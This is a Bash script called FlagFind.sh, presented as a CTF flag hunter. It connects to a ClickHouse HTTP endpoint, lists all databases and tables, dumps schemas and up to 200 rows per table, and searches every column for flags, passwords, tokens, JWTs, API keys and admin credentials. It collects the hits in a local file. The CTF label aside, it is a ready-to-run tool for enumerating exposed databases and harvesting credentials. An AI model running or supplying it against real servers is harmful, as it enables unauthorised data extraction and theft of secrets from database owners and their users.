#!/usr/bin/env bash
# ============================================================
#   FlagFind.sh — CTF Flag Hunter
#   Author  : amanseczx
#   Version : v1.0.4
# ============================================================

# ── Colors ───────────────────────────────────────────────────
BOLD='\033[1m'
DIM='\033[2m'
RED='\033[1;31m'
GREEN='\033[1;32m'
YELLOW='\033[1;33m'
BLUE='\033[1;34m'
CYAN='\033[1;36m'
MAGENTA='\033[1;35m'
WHITE='\033[1;37m'
ORANGE='\033[38;5;214m'
GRAY='\033[38;5;245m'
NC='\033[0m'

# ── Config ────────────────────────────────────────────────────
FOUND_FILE="/tmp/flagfind_results.txt"
TIMEOUT=25
VERSION="1.0.4"
AUTHOR="amanseczx"
TOTAL_HITS=0
TOTAL_DBS=0
TOTAL_TABLES=0
TOTAL_COLS=0
> "$FOUND_FILE"

# ── Helpers ───────────────────────────────────────────────────
info()    { echo -e "  ${BLUE}[INF]${NC} $*"; }
warn()    { echo -e "  ${YELLOW}[WRN]${NC} $*"; }
hit()     { echo -e "  ${GREEN}[HIT]${NC} $*"; }
error()   { echo -e "  ${RED}[ERR]${NC} $*"; }
phase()   { echo -e "\n  ${CYAN}${BOLD}[>>>]${NC} ${WHITE}${BOLD}$*${NC}"; }
divider() { echo -e "  ${GRAY}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"; }
thin()    { echo -e "  ${GRAY}────────────────────────────────────────────────────────────${NC}"; }

strip_ansi() { printf '%s' "$1" | sed 's/\x1b\[[0-9;]*[mK]//g'; }

# ── Check if a ClickHouse response is a real error ───────────
# Returns 0 (true) if output looks like HTML / DB error / empty
is_bad_response() {
  local out="$1"
  [[ -z "$out" ]]                          && return 0
  echo "$out" | grep -qi "<html"           && return 0
  echo "$out" | grep -qi "502 Bad Gateway" && return 0
  echo "$out" | grep -qi "DB::Exception"   && return 0
  echo "$out" | grep -qi "Code: [0-9]"     && return 0
  return 1
}

# ── Keyword highlighter ───────────────────────────────────────
highlight_keywords() {
  sed \
    -e "s/\(flag\|flg\|ctf\)/$(printf "${RED}${BOLD}")\\1$(printf "${NC}")/Ig" \
    -e "s/\(secret\|credential\|cred\)/$(printf "${MAGENTA}${BOLD}")\\1$(printf "${NC}")/Ig" \
    -e "s/\(token\|jwt\|bearer\)/$(printf "${YELLOW}${BOLD}")\\1$(printf "${NC}")/Ig" \
    -e "s/\(apikey\|api_key\|api\)/$(printf "${ORANGE}${BOLD}")\\1$(printf "${NC}")/Ig" \
    -e "s/\(password\|passwd\|pass\)/$(printf "${CYAN}${BOLD}")\\1$(printf "${NC}")/Ig" \
    -e "s/\(admin\|root\|superuser\)/$(printf "${BLUE}${BOLD}")\\1$(printf "${NC}")/Ig" \
    -e "s/\({[^}]*}\)/$(printf "${GREEN}${BOLD}")\\1$(printf "${NC}")/g"
}

is_interesting() {
  echo "$1" | grep -Eaiq \
    "flag|flg|ctf|secret|token|key|pass|password|credential|cred|admin|api|jwt|bearer|root|\{[^}]*\}"
}

# ── Banner ────────────────────────────────────────────────────
print_banner() {
  clear
  echo -e "${CYAN}${BOLD}"
  echo '  ███████╗██╗      █████╗  ██████╗ ███████╗██╗███╗   ██╗██████╗ '
  echo '  ██╔════╝██║     ██╔══██╗██╔════╝ ██╔════╝██║████╗  ██║██╔══██╗'
  echo '  █████╗  ██║     ███████║██║  ███╗█████╗  ██║██╔██╗ ██║██║  ██║'
  echo '  ██╔══╝  ██║     ██╔══██║██║   ██║██╔══╝  ██║██║╚██╗██║██║  ██║'
  echo '  ██║     ███████╗██║  ██║╚██████╔╝██║     ██║██║ ╚████║██████╔╝'
  echo '  ╚═╝     ╚══════╝╚═╝  ╚═╝ ╚═════╝ ╚═╝     ╚═╝╚═╝  ╚═══╝╚═════╝'
  echo -e "${NC}"
  echo -e "  ${GRAY} CTF Flag Hunter${NC}   ${CYAN}v${VERSION}${NC}   ${GRAY}by${NC} ${ORANGE}${BOLD}${AUTHOR}${NC}"
  echo -e "  ${GRAY}──────────────────────────────────────────────────────────${NC}"
  echo ""
}

# ── Spinner ───────────────────────────────────────────────────
spinner_pid=""
start_spinner() {
  local msg="$1"
  local sp=('⠋' '⠙' '⠹' '⠸' '⠼' '⠴' '⠦' '⠧' '⠇' '⠏')
  ( i=0
    while true; do
      printf "\r  ${CYAN}${sp[$i]}${NC}  ${GRAY}%-55s${NC}" "$msg"
      i=$(( (i+1) % 10 ))
      sleep 0.07
    done
  ) &
  spinner_pid=$!
  disown "$spinner_pid"
}
stop_spinner() {
  [[ -n "$spinner_pid" ]] && kill "$spinner_pid" 2>/dev/null && wait "$spinner_pid" 2>/dev/null
  printf "\r\033[2K"
  spinner_pid=""
}

# ══════════════════════════════════════════════════════════════
#  SCHEMA TABLE RENDERER (compact, ANSI-safe)
#  Used only for DESCRIBE TABLE output.
#  If data is bad/empty → prints a clean "No data" message.
# ══════════════════════════════════════════════════════════════
MAX_COL_W=40
_repeat() { printf "$1%.0s" $(seq 1 "$2"); }

print_schema_table() {
  local header_line="$1"; shift
  local -a rows=("$@")

  if [[ ${#rows[@]} -eq 0 ]]; then
    warn "  No schema data available."
    return
  fi

  local -a headers=()
  IFS='|' read -ra headers <<< "$header_line"
  local ncols=${#headers[@]}
  local -a widths=()

  for ((c=0; c<ncols; c++)); do
    widths[$c]=${#headers[$c]}
    (( widths[$c] < 4 )) && widths[$c]=4
  done

  for row in "${rows[@]}"; do
    IFS='|' read -ra cells <<< "$row"
    for ((c=0; c<ncols; c++)); do
      local clean="${cells[$c]:-}"
      (( ${#clean} > MAX_COL_W )) && clean="${clean:0:$((MAX_COL_W-3))}..."
      (( ${#clean} > widths[$c] )) && widths[$c]=${#clean}
    done
  done

  # borders
  local top="  ${GRAY}╔" sep="  ${GRAY}╠" bot="  ${GRAY}╚"
  for ((c=0; c<ncols; c++)); do
    local bar; bar=$(_repeat '═' $((widths[$c]+2)))
    top+="${bar}"; sep+="${bar}"; bot+="${bar}"
    if (( c < ncols-1 )); then top+="╦"; sep+="╬"; bot+="╩"
    else                       top+="╗"; sep+="╣"; bot+="╝"; fi
  done
  echo -e "${top}${NC}"

  # header
  local hrow="  ${GRAY}║${NC}"
  for ((c=0; c<ncols; c++)); do
    local h="${headers[$c]}"
    local pad=$(( widths[$c] - ${#h} ))
    (( pad < 0 )) && pad=0
    hrow+=" ${WHITE}${BOLD}${h}${NC}$(printf '%*s' $pad '') ${GRAY}║${NC}"
  done
  echo -e "$hrow"
  echo -e "${sep}${NC}"

  # rows
  local rnum=0
  for row in "${rows[@]}"; do
    IFS='|' read -ra cells <<< "$row"
    local drow="  ${GRAY}║${NC}"
    for ((c=0; c<ncols; c++)); do
      local clean="${cells[$c]:-}"
      (( ${#clean} > MAX_COL_W )) && clean="${clean:0:$((MAX_COL_W-3))}..."
      local hi; hi=$(echo "$clean" | highlight_keywords)
      local pad=$(( widths[$c] - ${#clean} ))
      (( pad < 0 )) && pad=0
      local rf=""; (( rnum % 2 == 0 )) && rf="${DIM}"
      drow+=" ${rf}${hi}${NC}$(printf '%*s' $pad '') ${GRAY}║${NC}"
    done
    echo -e "$drow"
    (( rnum++ ))
  done
  echo -e "${bot}${NC}"
}

# ── ClickHouse HTTP query ─────────────────────────────────────
ch_query() {
  curl -s --max-time "$TIMEOUT" \
       --data-binary "$1 FORMAT TSV" \
       "$TARGET" 2>/dev/null
}

# ── Schema display ────────────────────────────────────────────
show_schema() {
  local db="$1" tbl="$2"
  info "  ${WHITE}${BOLD}Schema${NC}  ${GRAY}→  ${db}.${tbl}${NC}"

  start_spinner "Fetching schema ${db}.${tbl}"
  local raw; raw=$(ch_query "DESCRIBE TABLE \`${db}\`.\`${tbl}\`")
  stop_spinner

  if is_bad_response "$raw"; then
    warn "  No schema data — ${db}.${tbl}"
    return
  fi

  local -a rows=()
  while IFS= read -r line; do
    [[ -z "$line" ]] && continue
    rows+=("$(echo "$line" | tr '\t' '|')")
  done <<< "$raw"

  [[ ${#rows[@]} -eq 0 ]] && warn "  No schema data — ${db}.${tbl}" && return
  print_schema_table "Column|Type|Default|Expression|Comment|Codec|TTL" "${rows[@]}"
}

# ── Full table dump — printed as clean key=value lines ───────
dump_table() {
  local db="$1" tbl="$2"

  start_spinner "Getting columns for ${db}.${tbl}"
  local cols_raw; cols_raw=$(ch_query "SELECT name FROM system.columns WHERE database='$db' AND table='$tbl'")
  stop_spinner

  if is_bad_response "$cols_raw"; then
    warn "  No data — ${db}.${tbl}"
    return
  fi

  local -a cols=()
  while IFS= read -r c; do [[ -n "$c" ]] && cols+=("$c"); done <<< "$cols_raw"
  [[ ${#cols[@]} -eq 0 ]] && warn "  No columns found — ${db}.${tbl}" && return
  (( TOTAL_COLS += ${#cols[@]} ))

  local sel; sel=$(printf 'toString(`%s`),' "${cols[@]}"); sel="${sel%,}"

  start_spinner "Dumping ${db}.${tbl}"
  local raw; raw=$(ch_query "SELECT ${sel} FROM \`${db}\`.\`${tbl}\` LIMIT 200")
  stop_spinner

  if is_bad_response "$raw"; then
    warn "  No data returned — ${db}.${tbl}"
    return
  fi

  local row_count=0
  echo ""
  info "  ${CYAN}Data dump${NC}  ${GRAY}→  ${WHITE}${db}.${tbl}${NC}"
  thin

  while IFS= read -r line; do
    [[ -z "$line" ]] && continue
    (( row_count++ ))
    # print each row as: col1=val  col2=val  col3=val ...
    IFS=$'\t' read -ra vals <<< "$line"
    local rowstr=""
    for ((i=0; i<${#cols[@]}; i++)); do
      local col="${cols[$i]:-col$i}"
      local val="${vals[$i]:-}"
      rowstr+="${GRAY}${col}${NC}=${CYAN}${val}${NC}  "
    done
    echo -e "  ${GRAY}[${row_count}]${NC}  $rowstr"
  done <<< "$raw"

  [[ $row_count -eq 0 ]] && warn "  No rows returned — ${db}.${tbl}"
  echo ""
}

# ══════════════════════════════════════════════════════════════
#  COMPREHENSIVE FLAG HUNT
#  Strategy 1: concat all columns per row → search entire row
#  Strategy 2: per-column individual search
#  All results saved to FOUND_FILE with dedup.
# ══════════════════════════════════════════════════════════════
hunt_table() {
  local db="$1" tbl="$2"

  start_spinner "Getting columns for hunt ${db}.${tbl}"
  local cols_raw; cols_raw=$(ch_query "SELECT name FROM system.columns WHERE database='$db' AND table='$tbl'")
  stop_spinner

  is_bad_response "$cols_raw" && warn "  Cannot hunt — ${db}.${tbl}" && return

  local -a cols=()
  while IFS= read -r c; do [[ -n "$c" ]] && cols+=("$c"); done <<< "$cols_raw"
  [[ ${#cols[@]} -eq 0 ]] && return

  # Build concat expression
  local concat_expr=""
  for col in "${cols[@]}"; do
    [[ -n "$concat_expr" ]] && concat_expr+=",' ',"
    concat_expr+="toString(\`${col}\`)"
  done
  concat_expr="concat(${concat_expr})"

  # ── Strategy 1: Full-row search ──────────────────────────
  local row_q="
SELECT ${concat_expr} AS _row
FROM \`${db}\`.\`${tbl}\`
WHERE lower(${concat_expr}) LIKE '%flag%'
   OR lower(${concat_expr}) LIKE '%flg%'
   OR lower(${concat_expr}) LIKE '%ctf%'
   OR lower(${concat_expr}) LIKE '%secret%'
   OR lower(${concat_expr}) LIKE '%token%'
   OR lower(${concat_expr}) LIKE '%jwt%'
   OR lower(${concat_expr}) LIKE '%bearer%'
   OR lower(${concat_expr}) LIKE '%credential%'
   OR lower(${concat_expr}) LIKE '%api%'
   OR lower(${concat_expr}) LIKE '%password%'
   OR lower(${concat_expr}) LIKE '%passwd%'
   OR lower(${concat_expr}) LIKE '%admin%'
   OR lower(${concat_expr}) LIKE '%root%'
   OR ${concat_expr}        LIKE '%{%'
LIMIT 500"

  start_spinner "Full-row hunt  ${db}.${tbl}"
  local raw; raw=$(ch_query "$row_q")
  stop_spinner

  if ! is_bad_response "$raw"; then
    while IFS= read -r line; do
      [[ -z "$line" ]] && continue
      grep -qxF "$line" "$FOUND_FILE" 2>/dev/null && continue
      local hi; hi=$(echo "$line" | highlight_keywords)
      hit "  ${CYAN}${db}.${tbl}${NC}  ${GRAY}→${NC}  ${hi}"
      echo "$line" >> "$FOUND_FILE"
      (( TOTAL_HITS++ ))
    done <<< "$raw"
  fi

  # ── Strategy 2: Per-column search ────────────────────────
  for col in "${cols[@]}"; do
    local col_q="
SELECT toString(\`${col}\`) AS val
FROM \`${db}\`.\`${tbl}\`
WHERE lower(toString(\`${col}\`)) LIKE '%flag%'
   OR lower(toString(\`${col}\`)) LIKE '%flg%'
   OR lower(toString(\`${col}\`)) LIKE '%ctf%'
   OR lower(toString(\`${col}\`)) LIKE '%secret%'
   OR lower(toString(\`${col}\`)) LIKE '%token%'
   OR lower(toString(\`${col}\`)) LIKE '%jwt%'
   OR lower(toString(\`${col}\`)) LIKE '%bearer%'
   OR lower(toString(\`${col}\`)) LIKE '%credential%'
   OR lower(toString(\`${col}\`)) LIKE '%api%'
   OR lower(toString(\`${col}\`)) LIKE '%password%'
   OR lower(toString(\`${col}\`)) LIKE '%passwd%'
   OR lower(toString(\`${col}\`)) LIKE '%admin%'
   OR lower(toString(\`${col}\`)) LIKE '%root%'
   OR toString(\`${col}\`) LIKE '%{%'
LIMIT 200"

    start_spinner "Column hunt    ${db}.${tbl}.${col}"
    local col_raw; col_raw=$(ch_query "$col_q")
    stop_spinner

    is_bad_response "$col_raw" && continue

    while IFS= read -r line; do
      [[ -z "$line" ]] && continue
      grep -qxF "$line" "$FOUND_FILE" 2>/dev/null && continue
      local hi; hi=$(echo "$line" | highlight_keywords)
      hit "  ${CYAN}${db}.${tbl}.${ORANGE}${col}${NC}  ${GRAY}→${NC}  ${hi}"
      echo "$line" >> "$FOUND_FILE"
      (( TOTAL_HITS++ ))
    done <<< "$col_raw"
  done
}

# ══════════════════════════════════════════════════════════════
#  FINAL FLAG DISPLAY — clean KEY = VALUE style, no tables
# ══════════════════════════════════════════════════════════════
print_final_flags() {
  local -a flags=("$@")
  local total=${#flags[@]}

  echo -e "  ${GREEN}${BOLD}✔  Found ${total} unique sensitive hit(s)${NC}"
  echo ""
  thin

  local i=0
  for f in "${flags[@]}"; do
    (( i++ ))
    local hi; hi=$(echo "$f" | highlight_keywords)
    # number badge
    printf "  ${CYAN}${BOLD}[%02d]${NC}  %s\n" "$i" "$hi"
    thin
  done
}

# ══════════════════════════════════════════════════════════════
#  MAIN
# ══════════════════════════════════════════════════════════════
print_banner

if [[ -n "$1" ]]; then
  TARGET="$1"
else
  echo -ne "  ${CYAN}${BOLD}Target URL${NC}  ${GRAY}»${NC}  "
  read -r TARGET
fi
TARGET="${TARGET%%/play*}"
TARGET="${TARGET%/}"
START_TS=$(date +%s)

echo ""
divider
printf "  ${GRAY}  Target  ${NC}  ${GREEN}${BOLD}%s${NC}\n"   "$TARGET"
printf "  ${GRAY}  Author  ${NC}  ${ORANGE}${BOLD}%s${NC}   ${GRAY}Version${NC}  ${CYAN}v%s${NC}\n" "$AUTHOR" "$VERSION"
printf "  ${GRAY}  Output  ${NC}  ${GRAY}%s${NC}\n"           "$FOUND_FILE"
printf "  ${GRAY}  Started ${NC}  ${GRAY}%s${NC}   ${GRAY}Timeout${NC}  ${CYAN}%ss${NC}\n" \
       "$(date '+%Y-%m-%d %H:%M:%S')" "$TIMEOUT"
divider

# ── Connectivity ──────────────────────────────────────────────
start_spinner "Testing connectivity to target"
PING=$(curl -s --max-time 10 "$TARGET" 2>/dev/null)
stop_spinner

if is_bad_response "$PING"; then
  error "No valid response from ${TARGET} — check URL or network."
  exit 1
fi
info "${GREEN}${BOLD}Connected${NC}  ${GRAY}→${NC}  ${GREEN}${TARGET}${NC}"
thin

# ── Phase 1: Databases ───────────────────────────────────────
phase "PHASE 1  ·  Database Enumeration"
thin

start_spinner "Fetching databases"
DATABASES_RAW=$(ch_query "SHOW DATABASES")
stop_spinner

if is_bad_response "$DATABASES_RAW"; then
  error "Could not list databases."
  exit 1
fi

# print db list
echo ""
while IFS= read -r db; do
  [[ -z "$db" ]] && continue
  echo -e "  ${GRAY}  ·  ${NC}${WHITE}${db}${NC}"
done <<< "$DATABASES_RAW"
echo ""

for DB in $DATABASES_RAW; do
  [[ "$DB" == "system" || "$DB" == "information_schema" || "$DB" == "INFORMATION_SCHEMA" ]] && continue
  (( TOTAL_DBS++ ))

  phase "PHASE 2  ·  Tables in  ${CYAN}${DB}${NC}"
  thin

  start_spinner "Listing tables in ${DB}"
  TABLES_RAW=$(ch_query "SHOW TABLES FROM \`$DB\`")
  stop_spinner

  if is_bad_response "$TABLES_RAW"; then
    warn "  No tables or access denied — ${DB}"
    continue
  fi

  # print table list
  echo ""
  while IFS= read -r tbl; do
    [[ -z "$tbl" ]] && continue
    echo -e "  ${GRAY}  ·  ${NC}${CYAN}${DB}${GRAY}.${NC}${WHITE}${tbl}${NC}"
  done <<< "$TABLES_RAW"
  echo ""

  for TABLE in $TABLES_RAW; do
    [[ -z "$TABLE" ]] && continue
    (( TOTAL_TABLES++ ))

    echo -e "\n  ${CYAN}${BOLD}▶ ${WHITE}${DB}${GRAY}.${CYAN}${TABLE}${NC}"
    thin

    # Schema
    show_schema "$DB" "$TABLE"

    # Data dump
    dump_table "$DB" "$TABLE"

    # Flag hunt
    info "  ${RED}${BOLD}Flag Hunt${NC}  ${GRAY}— scanning ${DB}.${TABLE}...${NC}"
    thin
    hunt_table "$DB" "$TABLE"
    echo ""
  done
done

(( TOTAL_DBS == 0 )) && warn "No user databases found."

END_TS=$(date +%s)
ELAPSED=$(( END_TS - START_TS ))

# ══════════════════════════════════════════════════════════════
#  FINAL SUMMARY
# ══════════════════════════════════════════════════════════════
echo ""
echo -e "${CYAN}${BOLD}"
echo "  ╔══════════════════════════════════════════════════════════════╗"
echo "  ║          🏴  FLAG HUNT  —  FINAL SUMMARY  🏴                ║"
echo "  ╚══════════════════════════════════════════════════════════════╝"
echo -e "${NC}"

echo -e "  ${GRAY}  Databases scanned  ${NC}${CYAN}${BOLD}${TOTAL_DBS}${NC}"
echo -e "  ${GRAY}  Tables    scanned  ${NC}${CYAN}${BOLD}${TOTAL_TABLES}${NC}"
echo -e "  ${GRAY}  Columns   scanned  ${NC}${CYAN}${BOLD}${TOTAL_COLS}${NC}"
echo -e "  ${GRAY}  Time elapsed       ${NC}${CYAN}${BOLD}${ELAPSED}s${NC}"
echo ""
divider
echo ""

if [[ -s "$FOUND_FILE" ]]; then
  mapfile -t FLAGS < <(sort -u "$FOUND_FILE")
  print_final_flags "${FLAGS[@]}"
else
  echo -e "  ${RED}${BOLD}  ✘  No flags or sensitive values found.${NC}"
fi

echo ""
divider
echo -e "  ${GRAY}  Saved to  ${NC}${WHITE}${FOUND_FILE}${NC}"
divider
echo -e "  ${DIM}  FlagFind.sh v${VERSION}  ·  by ${AUTHOR}  ·  done in ${ELAPSED}s${NC}"
echo ""
